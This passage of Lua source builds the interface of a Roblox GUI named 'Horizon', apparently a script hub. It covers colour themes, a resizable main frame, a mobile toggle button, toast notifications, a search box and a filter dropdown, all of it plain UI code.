    Rainbow         = { Background = Color3.fromRGB(15, 15, 15), Sidebar = Color3.fromRGB(22, 22, 22), Card = Color3.fromRGB(28, 28, 28), Accent = Color3.fromRGB(255, 255, 255), Text = Color3.fromRGB(255, 255, 255), MutedText = Color3.fromRGB(150, 150, 150), IsRainbow = true, Stroke = Color3.fromRGB(255, 255, 255) },
    Cyberpunk       = { Background = Color3.fromRGB(12, 10, 18), Sidebar = Color3.fromRGB(21, 15, 32), Card = Color3.fromRGB(30, 20, 45), Accent = Color3.fromRGB(241, 196, 15), Text = Color3.fromRGB(255, 255, 255), MutedText = Color3.fromRGB(160, 130, 190), Stroke = Color3.fromRGB(241, 196, 15) },
    Retrowave       = { Background = Color3.fromRGB(18, 11, 26), Sidebar = Color3.fromRGB(30, 14, 43), Card = Color3.fromRGB(45, 18, 64), Accent = Color3.fromRGB(255, 0, 127), Text = Color3.fromRGB(250, 250, 250), MutedText = Color3.fromRGB(170, 100, 200), Stroke = Color3.fromRGB(255, 0, 127) },
    Vampire         = { Background = Color3.fromRGB(15, 10, 10), Sidebar = Color3.fromRGB(26, 14, 14), Card = Color3.fromRGB(36, 16, 16), Accent = Color3.fromRGB(192, 41, 43), Text = Color3.fromRGB(245, 235, 235), MutedText = Color3.fromRGB(150, 110, 110), Stroke = Color3.fromRGB(192, 41, 43) },
    Stealth         = { Background = Color3.fromRGB(10, 10, 11), Sidebar = Color3.fromRGB(16, 16, 18), Card = Color3.fromRGB(24, 24, 27), Accent = Color3.fromRGB(110, 115, 120), Text = Color3.fromRGB(230, 230, 230), MutedText = Color3.fromRGB(100, 100, 105), Stroke = Color3.fromRGB(110, 115, 120) },
    OceanView       = { Background = Color3.fromRGB(10, 18, 22), Sidebar = Color3.fromRGB(14, 28, 36), Card = Color3.fromRGB(18, 40, 52), Accent = Color3.fromRGB(41, 128, 185), Text = Color3.fromRGB(240, 250, 255), MutedText = Color3.fromRGB(110, 150, 170), Stroke = Color3.fromRGB(41, 128, 185) },
    NeonOrange      = { Background = Color3.fromRGB(16, 14, 12), Sidebar = Color3.fromRGB(26, 21, 16), Card = Color3.fromRGB(38, 29, 20), Accent = Color3.fromRGB(230, 126, 34), Text = Color3.fromRGB(255, 248, 240), MutedText = Color3.fromRGB(160, 140, 120), Stroke = Color3.fromRGB(230, 126, 34) },
    Midnight        = { Background = Color3.fromRGB(8, 10, 15), Sidebar = Color3.fromRGB(12, 16, 26), Card = Color3.fromRGB(18, 24, 38), Accent = Color3.fromRGB(155, 89, 182), Text = Color3.fromRGB(240, 242, 250), MutedText = Color3.fromRGB(120, 130, 160), Stroke = Color3.fromRGB(155, 89, 182) },
    HotPink         = { Background = Color3.fromRGB(18, 10, 15), Sidebar = Color3.fromRGB(30, 14, 24), Card = Color3.fromRGB(42, 16, 33), Accent = Color3.fromRGB(234, 42, 124), Text = Color3.fromRGB(255, 240, 248), MutedText = Color3.fromRGB(170, 120, 150), Stroke = Color3.fromRGB(234, 42, 124) },
    Frostbite       = { Background = Color3.fromRGB(12, 17, 20), Sidebar = Color3.fromRGB(18, 27, 33), Card = Color3.fromRGB(26, 38, 46), Accent = Color3.fromRGB(26, 188, 156), Text = Color3.fromRGB(235, 245, 245), MutedText = Color3.fromRGB(120, 150, 160), Stroke = Color3.fromRGB(26, 188, 156) },
    RoyalGold       = { Background = Color3.fromRGB(15, 14, 10), Sidebar = Color3.fromRGB(24, 22, 14), Card = Color3.fromRGB(36, 32, 18), Accent = Color3.fromRGB(212, 175, 55), Text = Color3.fromRGB(250, 248, 240), MutedText = Color3.fromRGB(150, 140, 110), Stroke = Color3.fromRGB(212, 175, 55) },
    DeepPurple      = { Background = Color3.fromRGB(12, 9, 16), Sidebar = Color3.fromRGB(20, 14, 28), Card = Color3.fromRGB(28, 18, 41), Accent = Color3.fromRGB(142, 68, 173), Text = Color3.fromRGB(245, 240, 250), MutedText = Color3.fromRGB(140, 120, 160), Stroke = Color3.fromRGB(142, 68, 173) },
    TokyoNight      = { Background = Color3.fromRGB(10, 12, 18), Sidebar = Color3.fromRGB(15, 19, 28), Card = Color3.fromRGB(22, 27, 41), Accent = Color3.fromRGB(0, 204, 255), Text = Color3.fromRGB(240, 244, 255), MutedText = Color3.fromRGB(130, 145, 175), Stroke = Color3.fromRGB(0, 204, 255) },
    Crimson         = { Background = Color3.fromRGB(14, 10, 11), Sidebar = Color3.fromRGB(24, 14, 16), Card = Color3.fromRGB(36, 18, 22), Accent = Color3.fromRGB(214, 48, 49), Text = Color3.fromRGB(255, 240, 240), MutedText = Color3.fromRGB(160, 120, 125), Stroke = Color3.fromRGB(214, 48, 49) },
    ToxicGreen      = { Background = Color3.fromRGB(9, 14, 10), Sidebar = Color3.fromRGB(14, 24, 15), Card = Color3.fromRGB(18, 36, 20), Accent = Color3.fromRGB(0, 255, 100), Text = Color3.fromRGB(240, 255, 240), MutedText = Color3.fromRGB(110, 150, 115), Stroke = Color3.fromRGB(0, 255, 100) },
    Sakura          = { Background = Color3.fromRGB(20, 15, 17), Sidebar = Color3.fromRGB(33, 22, 26), Card = Color3.fromRGB(46, 28, 35), Accent = Color3.fromRGB(255, 183, 197), Text = Color3.fromRGB(255, 245, 247), MutedText = Color3.fromRGB(180, 140, 150), Stroke = Color3.fromRGB(255, 183, 197) },
    Nord            = { Background = Color3.fromRGB(46, 52, 64), Sidebar = Color3.fromRGB(59, 66, 82), Card = Color3.fromRGB(76, 86, 106), Accent = Color3.fromRGB(136, 192, 208), Text = Color3.fromRGB(236, 239, 244), MutedText = Color3.fromRGB(143, 188, 187), Stroke = Color3.fromRGB(136, 192, 208) },
    Gruvbox         = { Background = Color3.fromRGB(40, 40, 40), Sidebar = Color3.fromRGB(50, 48, 47), Card = Color3.fromRGB(60, 56, 54), Accent = Color3.fromRGB(250, 189, 47), Text = Color3.fromRGB(235, 219, 178), MutedText = Color3.fromRGB(146, 131, 116), Stroke = Color3.fromRGB(250, 189, 47) },
    Dracula         = { Background = Color3.fromRGB(40, 42, 54), Sidebar = Color3.fromRGB(33, 34, 44), Card = Color3.fromRGB(68, 71, 90), Accent = Color3.fromRGB(255, 121, 198), Text = Color3.fromRGB(248, 248, 242), MutedText = Color3.fromRGB(98, 114, 164), Stroke = Color3.fromRGB(255, 121, 198) },
    Synthwave       = { Background = Color3.fromRGB(38, 35, 53), Sidebar = Color3.fromRGB(44, 37, 62), Card = Color3.fromRGB(57, 46, 82), Accent = Color3.fromRGB(255, 113, 206), Text = Color3.fromRGB(244, 244, 250), MutedText = Color3.fromRGB(244, 222, 44), Stroke = Color3.fromRGB(255, 113, 206) },
    Forest          = { Background = Color3.fromRGB(15, 22, 16), Sidebar = Color3.fromRGB(22, 33, 24), Card = Color3.fromRGB(31, 46, 34), Accent = Color3.fromRGB(168, 215, 150), Text = Color3.fromRGB(240, 248, 240), MutedText = Color3.fromRGB(120, 145, 125), Stroke = Color3.fromRGB(168, 215, 150) },
    Espresso        = { Background = Color3.fromRGB(21, 16, 14), Sidebar = Color3.fromRGB(33, 24, 21), Card = Color3.fromRGB(46, 34, 30), Accent = Color3.fromRGB(210, 145, 115), Text = Color3.fromRGB(247, 240, 235), MutedText = Color3.fromRGB(145, 125, 115), Stroke = Color3.fromRGB(210, 145, 115) },
    Void            = { Background = Color3.fromRGB(5, 5, 5), Sidebar = Color3.fromRGB(10, 10, 10), Card = Color3.fromRGB(15, 15, 15), Accent = Color3.fromRGB(255, 0, 0), Text = Color3.fromRGB(220, 220, 220), MutedText = Color3.fromRGB(70, 70, 70), Stroke = Color3.fromRGB(255, 0, 0) },
    Nebula          = { Background = Color3.fromRGB(11, 9, 21), Sidebar = Color3.fromRGB(21, 14, 36), Card = Color3.fromRGB(34, 20, 56), Accent = Color3.fromRGB(0, 233, 255), Text = Color3.fromRGB(245, 230, 255), MutedText = Color3.fromRGB(160, 120, 210), Stroke = Color3.fromRGB(0, 233, 255) },
    RoseGold        = { Background = Color3.fromRGB(26, 22, 23), Sidebar = Color3.fromRGB(41, 33, 35), Card = Color3.fromRGB(56, 44, 47), Accent = Color3.fromRGB(190, 133, 136), Text = Color3.fromRGB(250, 242, 243), MutedText = Color3.fromRGB(150, 125, 128), Stroke = Color3.fromRGB(190, 133, 136) },
    Bioluminescence = { Background = Color3.fromRGB(6, 14, 24), Sidebar = Color3.fromRGB(10, 25, 41), Card = Color3.fromRGB(15, 38, 61), Accent = Color3.fromRGB(0, 255, 220), Text = Color3.fromRGB(225, 245, 255), MutedText = Color3.fromRGB(100, 140, 170), Stroke = Color3.fromRGB(0, 255, 220) },
    Amber           = { Background = Color3.fromRGB(18, 13, 9), Sidebar = Color3.fromRGB(28, 20, 14), Card = Color3.fromRGB(41, 29, 18), Accent = Color3.fromRGB(245, 158, 11), Text = Color3.fromRGB(254, 243, 199), MutedText = Color3.fromRGB(180, 140, 110), Stroke = Color3.fromRGB(245, 158, 11) },
    Slate           = { Background = Color3.fromRGB(30, 41, 59), Sidebar = Color3.fromRGB(15, 23, 42), Card = Color3.fromRGB(51, 65, 85), Accent = Color3.fromRGB(56, 189, 248), Text = Color3.fromRGB(248, 250, 252), MutedText = Color3.fromRGB(148, 163, 184), Stroke = Color3.fromRGB(56, 189, 248) },
    PureDark        = { Background = Color3.fromRGB(0, 0, 0), Sidebar = Color3.fromRGB(10, 10, 10), Card = Color3.fromRGB(18, 18, 18), Accent = Color3.fromRGB(255, 255, 255), Text = Color3.fromRGB(255, 255, 255), MutedText = Color3.fromRGB(120, 120, 120), Stroke = Color3.fromRGB(255, 255, 255) },
    Charcoal        = { Background = Color3.fromRGB(20, 20, 20), Sidebar = Color3.fromRGB(28, 28, 28), Card = Color3.fromRGB(36, 36, 36), Accent = Color3.fromRGB(241, 196, 15), Text = Color3.fromRGB(240, 240, 240), MutedText = Color3.fromRGB(130, 130, 130), Stroke = Color3.fromRGB(241, 196, 15) },
    DarkBlue        = { Background = Color3.fromRGB(10, 14, 26), Sidebar = Color3.fromRGB(15, 22, 42), Card = Color3.fromRGB(22, 32, 60), Accent = Color3.fromRGB(30, 144, 255), Text = Color3.fromRGB(240, 245, 255), MutedText = Color3.fromRGB(120, 140, 180), Stroke = Color3.fromRGB(30, 144, 255) },
    Amethyst        = { Background = Color3.fromRGB(19, 11, 25), Sidebar = Color3.fromRGB(29, 18, 38), Card = Color3.fromRGB(42, 27, 54), Accent = Color3.fromRGB(160, 32, 240), Text = Color3.fromRGB(248, 240, 255), MutedText = Color3.fromRGB(155, 130, 175), Stroke = Color3.fromRGB(160, 32, 240) },
    
    DeepSlate       = { Background = Color3.fromRGB(24, 26, 31), Sidebar = Color3.fromRGB(32, 35, 43), Card = Color3.fromRGB(44, 48, 59), Accent = Color3.fromRGB(0, 122, 255), Text = Color3.fromRGB(240, 240, 245), MutedText = Color3.fromRGB(140, 145, 155), Stroke = Color3.fromRGB(0, 122, 255) },
    MintDark        = { Background = Color3.fromRGB(12, 22, 18), Sidebar = Color3.fromRGB(18, 33, 27), Card = Color3.fromRGB(26, 46, 38), Accent = Color3.fromRGB(46, 184, 134), Text = Color3.fromRGB(235, 245, 240), MutedText = Color3.fromRGB(130, 150, 140), Stroke = Color3.fromRGB(46, 184, 134) },
    CandyDark       = { Background = Color3.fromRGB(28, 18, 24), Sidebar = Color3.fromRGB(41, 26, 35), Card = Color3.fromRGB(56, 36, 48), Accent = Color3.fromRGB(255, 150, 200), Text = Color3.fromRGB(255, 240, 245), MutedText = Color3.fromRGB(180, 145, 165), Stroke = Color3.fromRGB(255, 150, 200) },
    ObsidianMono    = { Background = Color3.fromRGB(12, 12, 12), Sidebar = Color3.fromRGB(18, 18, 18), Card = Color3.fromRGB(26, 26, 26), Accent = Color3.fromRGB(180, 180, 180), Text = Color3.fromRGB(240, 240, 240), MutedText = Color3.fromRGB(130, 130, 135), Stroke = Color3.fromRGB(180, 180, 180) } 
}

local CurrentTheme = ClientConfig.Theme
local CurrentCategory = "Home"
local UI_Visible = true
local ListeningForBind = false
local ListeningForMouseBind = false
local MouseUnlocked = false
local DropdownExpanded = false
local CurrentFilterType = "All"
local FilterDropdownExpanded = false

task.spawn(function()
	pcall(function() if setfpscap then setfpscap(240) end end)
	while true do
		if MouseUnlocked then
			pcall(function()
				UserInputService.MouseBehavior = Enum.MouseBehavior.Default
			end)
			task.wait(0.1)
		else
			task.wait(0.5)
		end
	end
end)

local ScreenGui = Instance.new("ScreenGui")
ScreenGui.Name = "HorizonNexusHub"
ScreenGui.ResetOnSpawn = false
ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
ScreenGui.IgnoreGuiInset = true
ScreenGui.DisplayOrder = 999
pcall(function() ScreenGui.ScreenInsets = Enum.ScreenInsets.None end)
ScreenGui.Parent = TargetParent

local FrameContainer = Instance.new("Frame")
FrameContainer.Name = "MainFrame"
FrameContainer.Position = UDim2.new(0.5, 0, 0.5, 0)
FrameContainer.AnchorPoint = Vector2.new(0.5, 0.5)
FrameContainer.BorderSizePixel = 0
FrameContainer.Active = true
FrameContainer.BackgroundTransparency = 1 
FrameContainer.Visible = false
FrameContainer.ZIndex = 2
FrameContainer.Parent = ScreenGui
Instance.new("UICorner", FrameContainer).CornerRadius = UDim.new(0, 14)

local FrameStroke = Instance.new("UIStroke")
FrameStroke.Name = "MainFrameStroke"
FrameStroke.Thickness = 1.5
FrameStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
FrameStroke.Transparency = 0.15
FrameStroke.Color = Color3.fromRGB(46, 204, 113) 
FrameStroke.Parent = FrameContainer

local UserInputService = game:GetService("UserInputService")
local IsMobileDevice = UserInputService.TouchEnabled and (not UserInputService.KeyboardEnabled or UserInputService.GyroscopeEnabled)

local function GetDeviceTargetBounds(isAnimationStart)
    if IsMobileDevice then
        return isAnimationStart and UDim2.new(0.92, 0, 0.70, 0) or UDim2.new(0.94, 0, 0.78, 0)
    else
        return isAnimationStart and UDim2.new(0, 750, 0, 510) or UDim2.new(0, 820, 0, 560)
    end
end

if IsMobileDevice then
    local UIAspectRatioConstraint = Instance.new("UIAspectRatioConstraint")
    UIAspectRatioConstraint.AspectRatio = 1.35
    UIAspectRatioConstraint.AspectType = Enum.AspectType.ScaleWithParentSize
    UIAspectRatioConstraint.DominantAxis = Enum.DominantAxis.Width
    UIAspectRatioConstraint.Parent = FrameContainer
end

FrameContainer.Size = GetDeviceTargetBounds(false)

local HubUIScale = Instance.new("UIScale")
HubUIScale.Name = "HubUIScale"
HubUIScale.Parent = FrameContainer

local function ApplyUIScale()
	local scale = tonumber(ClientConfig.UIScale) or 0
	if scale <= 0 then
		if IsMobileDevice then
			local cam = workspace.CurrentCamera
			local vx = cam and cam.ViewportSize.X or 800
			if vx < 420 then scale = 0.78
			elseif vx < 520 then scale = 0.85
			elseif vx < 700 then scale = 0.92
			else scale = 1
			end
		else
			scale = 1
		end
	end
	HubUIScale.Scale = math.clamp(scale, 0.6, 1.35)
end
task.defer(ApplyUIScale)
pcall(function()
	workspace:GetPropertyChangedSignal("CurrentCamera"):Connect(function()
		task.defer(ApplyUIScale)
	end)
end)

local MobileToggleBtn = nil
if IsMobileDevice then
	MobileToggleBtn = Instance.new("TextButton")
	MobileToggleBtn.Name = "HorizonMobileToggle"
	MobileToggleBtn.Size = UDim2.new(0, 52, 0, 52)
	MobileToggleBtn.Position = UDim2.new(1, -70, 0.5, -26)
	MobileToggleBtn.AnchorPoint = Vector2.new(0, 0.5)
	MobileToggleBtn.BackgroundColor3 = Color3.fromRGB(46, 204, 113)
	MobileToggleBtn.Text = "H"
	MobileToggleBtn.Font = Enum.Font.GothamBlack
	MobileToggleBtn.TextSize = 22
	MobileToggleBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
	MobileToggleBtn.ZIndex = 100
	MobileToggleBtn.Parent = ScreenGui
	Instance.new("UICorner", MobileToggleBtn).CornerRadius = UDim.new(1, 0)
	local mtStroke = Instance.new("UIStroke")
	mtStroke.Color = Color3.fromRGB(255, 255, 255)
	mtStroke.Thickness = 1.5
	mtStroke.Transparency = 0.5
	mtStroke.Parent = MobileToggleBtn

	local mtDragging = false
	local mtDragStart, mtStartPos
	MobileToggleBtn.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.Touch or input.UserInputType == Enum.UserInputType.MouseButton1 then
			mtDragging = true
			mtDragStart = input.Position
			mtStartPos = MobileToggleBtn.Position
			input.Changed:Connect(function()
				if input.UserInputState == Enum.UserInputState.End then
					mtDragging = false
				end
			end)
		end
	end)
	UserInputService.InputChanged:Connect(function(input)
		if mtDragging and (input.UserInputType == Enum.UserInputType.Touch or input.UserInputType == Enum.UserInputType.MouseMovement) then
			local delta = input.Position - mtDragStart
			MobileToggleBtn.Position = UDim2.new(
				mtStartPos.X.Scale, mtStartPos.X.Offset + delta.X,
				mtStartPos.Y.Scale, mtStartPos.Y.Offset + delta.Y
			)
		end
	end)

	MobileToggleBtn.MouseButton1Click:Connect(function()
		PlaySoundEffect(AUDIO_CLICK, 0.4)
		UI_Visible = not UI_Visible
		if UI_Visible then
			FrameContainer.Visible = true
			FrameContainer.Size = GetDeviceTargetBounds(true)
			TweenService:Create(FrameContainer, TweenInfo.new(0.35, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
				Size = GetDeviceTargetBounds(false)
			}):Play()
		else
			TweenService:Create(FrameContainer, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.In), {
				Size = GetDeviceTargetBounds(true)
			}):Play()
			task.delay(0.25, function()
				if not UI_Visible then FrameContainer.Visible = false end
			end)
		end
	end)
end

local function ApplyHoverAnimation(button, targetProperties, returnProperties)
	local originalSize = button.Size
	local originalPosition = button.Position
	button.MouseEnter:Connect(function()
		TweenService:Create(button, TweenInfo.new(0.25, Enum.EasingStyle.Back, Enum.EasingDirection.Out), targetProperties):Play()
		if button:IsA("TextButton") and button.Size.X.Offset > 40 then
			TweenService:Create(button, TweenInfo.new(0.25, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {
				Size = UDim2.new(originalSize.X.Scale, originalSize.X.Offset + 6, originalSize.Y.Scale, originalSize.Y.Offset + 2)
			}):Play()
		end
	end)
	button.MouseLeave:Connect(function()
		TweenService:Create(button, TweenInfo.new(0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), returnProperties):Play()
		TweenService:Create(button, TweenInfo.new(0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {Size = originalSize, Position = originalPosition}):Play()
	end)
end

local function GetAccentColor()
	if Themes[CurrentTheme] and Themes[CurrentTheme].IsRainbow then
		return RainbowColor
	end
	return Themes[CurrentTheme].Accent
end

local NotificationContainer = Instance.new("Frame")
NotificationContainer.Name = "NotificationContainer"
NotificationContainer.Size = UDim2.new(0, 310, 1, -50)
NotificationContainer.Position = UDim2.new(1, -335, 0, 25)
NotificationContainer.BackgroundTransparency = 1
NotificationContainer.ZIndex = 50 
NotificationContainer.Parent = ScreenGui

local NotificationLayout = Instance.new("UIListLayout")
NotificationLayout.SortOrder = Enum.SortOrder.LayoutOrder
NotificationLayout.VerticalAlignment = Enum.VerticalAlignment.Bottom
NotificationLayout.Padding = UDim.new(0, 15)
NotificationLayout.Parent = NotificationContainer

local function SendNotificationToast(message, notificationType)
	if ClientConfig.ShowNotifications == false then return end
	PlaySoundEffect(AUDIO_CLICK, 0.6)
	notificationType = notificationType or "info"
	
	local activeTheme = Themes[CurrentTheme] or Themes.DefaultDark
	local themeColor = (activeTheme.IsRainbow and RainbowColor) or activeTheme.Accent
	
	local typeIcons = {
		info = "i",
		success = "✓",
		warning = "!",
		error = "✕"
	}
	
	local typeTitles = {
		info = "System Notification",
		success = "Success",
		warning = "Warning",
		error = "Error Encountered"
	}
	
	local icon = typeIcons[notificationType] or typeIcons.info
	local titleText = typeTitles[notificationType] or typeTitles.info

	local Toast = Instance.new("Frame")
	Toast.Name = "Notification_" .. tick()
	Toast.Size = UDim2.new(0, 310, 0, 85)
	Toast.Position = UDim2.new(1, 400, 1, 0)
	Toast.BackgroundColor3 = Color3.fromRGB(15, 17, 20)
	Toast.BackgroundTransparency = 0.1
	Toast.BorderSizePixel = 0
	Toast.ZIndex = 100
	Toast.ClipsDescendants = true
	Toast.Parent = NotificationContainer
	Instance.new("UICorner", Toast).CornerRadius = UDim.new(0, 12)

	local ToastStroke = Instance.new("UIStroke")
	ToastStroke.Color = themeColor
	ToastStroke.Thickness = 1.2
	ToastStroke.Transparency = 0.4
	ToastStroke.Parent = Toast

	local IconBack = Instance.new("Frame")
	IconBack.Size = UDim2.new(0, 42, 0, 42)
	IconBack.Position = UDim2.new(0, 16, 0.5, -21)
	IconBack.BackgroundColor3 = themeColor
	IconBack.BackgroundTransparency = 0.85
	IconBack.ZIndex = 101
	IconBack.Parent = Toast
	Instance.new("UICorner", IconBack).CornerRadius = UDim.new(0, 14)

	local IconStroke = Instance.new("UIStroke")
	IconStroke.Color = themeColor
	IconStroke.Thickness = 1.5
	IconStroke.Transparency = 0.2
	IconStroke.Parent = IconBack

	local IconLabel = Instance.new("TextLabel")
	IconLabel.Size = UDim2.new(1, 0, 1, 0)
	IconLabel.Font = Enum.Font.GothamBlack
	IconLabel.TextSize = 20
	IconLabel.TextColor3 = themeColor
	IconLabel.Text = icon
	IconLabel.BackgroundTransparency = 1
	IconLabel.ZIndex = 102
	IconLabel.Parent = IconBack

	local Title = Instance.new("TextLabel")
	Title.Text = string.upper(titleText)
	Title.Size = UDim2.new(1, -85, 0, 20)
	Title.Position = UDim2.new(0, 72, 0, 14)
	Title.Font = Enum.Font.GothamBold
	Title.TextSize = 12
	Title.TextColor3 = Color3.fromRGB(255, 255, 255)
	Title.BackgroundTransparency = 1
	Title.TextXAlignment = Enum.TextXAlignment.Left
	Title.ZIndex = 101
	Title.Parent = Toast

	local MsgLabel = Instance.new("TextLabel")
	MsgLabel.Size = UDim2.new(1, -85, 0, 36)
	MsgLabel.Position = UDim2.new(0, 72, 0, 36)
	MsgLabel.Font = Enum.Font.GothamMedium
	MsgLabel.TextSize = 11
	MsgLabel.TextColor3 = Color3.fromRGB(190, 195, 200)
	MsgLabel.TextWrapped = true
	MsgLabel.TextXAlignment = Enum.TextXAlignment.Left
	MsgLabel.TextYAlignment = Enum.TextYAlignment.Top
	MsgLabel.BackgroundTransparency = 1
	MsgLabel.ZIndex = 101
	MsgLabel.Text = message
	MsgLabel.Parent = Toast

	local ProgressBar = Instance.new("Frame")
	ProgressBar.Size = UDim2.new(1, 0, 0, 3)
	ProgressBar.Position = UDim2.new(0, 0, 1, -3)
	ProgressBar.BackgroundColor3 = themeColor
	ProgressBar.BorderSizePixel = 0
	ProgressBar.ZIndex = 102
	ProgressBar.Parent = Toast
	Instance.new("UICorner", ProgressBar).CornerRadius = UDim.new(0, 3)

	TweenService:Create(Toast, TweenInfo.new(0.5, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {
		Position = UDim2.new(1, -320, 1, 0)
	}):Play()

	TweenService:Create(ProgressBar, TweenInfo.new(4.5, Enum.EasingStyle.Linear, Enum.EasingDirection.In), {
		Size = UDim2.new(0, 0, 0, 3)
	}):Play()

	task.delay(4.5, function()
		if not Toast or not Toast.Parent then return end
		local exitTween = TweenService:Create(Toast, TweenInfo.new(0.4, Enum.EasingStyle.Back, Enum.EasingDirection.In), {
			Position = UDim2.new(1, 400, 1, 0)
		})
		exitTween:Play()
		exitTween.Completed:Connect(function()
			if Toast and Toast.Parent then Toast:Destroy() end
		end)
	end)
end

local TopBar = Instance.new("Frame")
TopBar.Name = "TopBar"
TopBar.Size = UDim2.new(1, 0, 0, 65)
TopBar.BackgroundTransparency = 1
TopBar.ZIndex = 2
TopBar.Parent = FrameContainer

local TitleLabel = Instance.new("TextLabel")
TitleLabel.Name = "HubTitle"
TitleLabel.Text = "Horizon"
TitleLabel.Size = UDim2.new(0, 120, 1, 0)
TitleLabel.Position = UDim2.new(0, 24, 0, 0)
TitleLabel.Font = Enum.Font.GothamBold
TitleLabel.TextSize = 24
TitleLabel.TextXAlignment = Enum.TextXAlignment.Left
TitleLabel.BackgroundTransparency = 1
TitleLabel.Parent = TopBar

local SearchBox = Instance.new("TextBox")
SearchBox.Name = "SearchBox"
SearchBox.PlaceholderText = "Search..."
SearchBox.Text = ""
SearchBox.Size = UDim2.new(0, 170, 0, 36)
SearchBox.Position = UDim2.new(0, 130, 0.5, -18)
SearchBox.Font = Enum.Font.GothamSemibold
SearchBox.TextSize = 13
SearchBox.TextColor3 = Color3.fromRGB(240, 240, 240)
SearchBox.PlaceholderColor3 = Color3.fromRGB(80, 80, 80)
SearchBox.BackgroundColor3 = Color3.fromRGB(20, 22, 21)
SearchBox.TextXAlignment = Enum.TextXAlignment.Left
SearchBox.Parent = TopBar

local SearchPadding = Instance.new("UIPadding")
SearchPadding.PaddingLeft = UDim.new(0, 14)
SearchPadding.Parent = SearchBox
Instance.new("UICorner", SearchBox).CornerRadius = UDim.new(0, 10)

local FilterSelector = Instance.new("TextButton")
FilterSelector.Name = "FilterSelector"
FilterSelector.Size = UDim2.new(0, 130, 0, 36)
FilterSelector.Position = UDim2.new(0, 310, 0.5, -18)
FilterSelector.Font = Enum.Font.GothamSemibold
FilterSelector.TextSize = 12
FilterSelector.Text = "Filter: All"
FilterSelector.TextColor3 = Color3.fromRGB(240, 240, 240)
FilterSelector.BackgroundColor3 = Color3.fromRGB(20, 22, 21)
FilterSelector.ZIndex = 30
FilterSelector.Parent = TopBar
Instance.new("UICorner", FilterSelector).CornerRadius = UDim.new(0, 10)
ApplyHoverAnimation(FilterSelector, {BackgroundColor3 = Color3.fromRGB(28, 31, 30)}, {BackgroundColor3 = Color3.fromRGB(20, 22, 21)})

local FilterArrow = Instance.new("TextLabel")
FilterArrow.Size = UDim2.new(0, 25, 1, 0)
FilterArrow.Position = UDim2.new(1, -25, 0, 0)
FilterArrow.Font = Enum.Font.GothamBold
FilterArrow.TextSize = 10
FilterArrow.Text = "▼"
FilterArrow.TextColor3 = Color3.fromRGB(140, 145, 140)
FilterArrow.BackgroundTransparency = 1
FilterArrow.ZIndex = 31
FilterArrow.Parent = FilterSelector

local FilterContainer = Instance.new("Frame")
FilterContainer.Name = "FilterContainer"
FilterContainer.Size = UDim2.new(1, 0, 0, 0)
FilterContainer.Position = UDim2.new(0, 0, 1, 4)
FilterContainer.BackgroundColor3 = Color3.fromRGB(24, 26, 25)
FilterContainer.BorderSizePixel = 0
FilterContainer.ClipsDescendants = true
FilterContainer.ZIndex = 32
FilterContainer.Visible = false
FilterContainer.Parent = FilterSelector
Instance.new("UICorner", FilterContainer).CornerRadius = UDim.new(0, 8)

local FilterListLayout = Instance.new("UIListLayout")
FilterListLayout.Padding = UDim.new(0, 2)
FilterListLayout.Parent = FilterContainer

local FilterOptions = {"All", "Free", "Paid", "Key System", "No Key", "A-Z", "Z-A"}
local function RenderScriptsViewEngine(searchFilter) end
local function ApplyColorThemeScheme() end

for _, optionName in ipairs(FilterOptions) do
	local OBtn = Instance.new("TextButton")
	OBtn.Name = optionName
	OBtn.Text = "  " .. optionName
	OBtn.Size = UDim2.new(1, 0, 0, 28)
	OBtn.Font = Enum.Font.GothamSemibold
	OBtn.TextSize = 11
	OBtn.TextColor3 = Color3.fromRGB(220, 220, 220)
	OBtn.BackgroundTransparency = 1
	OBtn.TextXAlignment = Enum.TextXAlignment.Left
	OBtn.ZIndex = 33
	OBtn.Parent = FilterContainer

	ApplyHoverAnimation(OBtn, {BackgroundTransparency = 0.9, TextColor3 = Color3.fromRGB(255, 255, 255)}, {BackgroundTransparency = 1, TextColor3 = Color3.fromRGB(220, 220, 220)})

	OBtn.MouseButton1Click:Connect(function()
		PlaySoundEffect(AUDIO_CLICK, 0.4)
		CurrentFilterType = optionName
		FilterSelector.Text = "Filter: " .. optionName
		FilterDropdownExpanded = false
		FilterArrow.Text = "▼"
		TweenService:Create(FilterContainer, TweenInfo.new(0.25, Enum.EasingStyle.Quart, Enum.EasingDirection.In), {Size = UDim2.new(1, 0, 0, 0)}):Play()
		task.delay(0.25, function() FilterContainer.Visible = false end)
		RenderScriptsViewEngine(SearchBox.Text)
	end)
end

FilterSelector.MouseButton1Click:Connect(function()
	PlaySoundEffect(AUDIO_CLICK, 0.4)
	FilterDropdownExpanded = not FilterDropdownExpanded
	FilterArrow.Text = FilterDropdownExpanded and "▲" or "▼"
	if FilterDropdownExpanded then
		FilterContainer.Visible = true
		TweenService:Create(FilterContainer, TweenInfo.new(0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {Size = UDim2.new(1, 0, 0, #FilterOptions * 30)}):Play()
	else
		TweenService:Create(FilterContainer, TweenInfo.new(0.25, Enum.EasingStyle.Quart, Enum.EasingDirection.In), {Size = UDim2.new(1, 0, 0, 0)}):Play()
		task.delay(0.25, function() FilterContainer.Visible = false end)
	end
end)

local StatsFrame = Instance.new("Frame")
StatsFrame.Name = "StatsFrame"
StatsFrame.Size = UDim2.new(0, 140, 0, 30)
StatsFrame.Position = UDim2.new(1, -260, 0.5, -15)
StatsFrame.BackgroundTransparency = 1
StatsFrame.Visible = ClientConfig.ShowStats
StatsFrame.Parent = TopBar

local StatsLayout = Instance.new("UIListLayout")
StatsLayout.FillDirection = Enum.FillDirection.Horizontal
StatsLayout.HorizontalAlignment = Enum.HorizontalAlignment.Right
StatsLayout.VerticalAlignment = Enum.VerticalAlignment.Center
StatsLayout.Padding = UDim.new(0, 12)
StatsLayout.Parent = StatsFrame

local FpsDisplay = Instance.new("TextLabel")
FpsDisplay.Font = Enum.Font.GothamBold
FpsDisplay.TextSize = 11
FpsDisplay.TextXAlignment = Enum.TextXAlignment.Right
FpsDisplay.BackgroundTransparency = 1
